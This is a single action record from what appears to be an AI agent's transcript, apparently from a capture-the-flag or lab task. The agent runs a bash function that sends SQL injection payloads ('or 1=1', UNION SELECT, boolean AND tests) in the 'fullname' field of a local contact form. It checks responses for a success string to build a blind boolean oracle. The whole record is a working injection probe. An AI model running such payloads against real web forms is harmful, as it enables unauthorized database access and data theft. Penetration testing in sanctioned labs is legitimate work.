# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"t(){ curl -s -o /tmp/r.txt -w '%{http_code}|%{time_total}|' -X POST http://127.0.0.1:32867/send.php --data-urlencode \"email=a@b.com\" --data-urlencode \"fullname=$1\" --data-urlencode \"phone=123\" --data-urlencode \"subject=t\"; s=$(grep -c 'Contact sent successfully' /tmp/r.txt); echo \"$s | $1\"; }\nt test\nt \"test'\"\nt \"test' -- \"\nt \"test' or 1=1 -- \"\nt \"test' || 1=1 -- \"\nt \"test' || '1'='1\"\nt \"test' AND 'a'='a\"\nt \"test' AND 'a'='b\"\nt \"test' UNION SELECT 1 -- \"\nt \"test'; -- \"\nt \"test' AND 1=(SELECT 1) -- \"\nt \"test' AND 1=(SELECT 2) -- \""},"identifier":"curl_fullname_oracle2"}
```

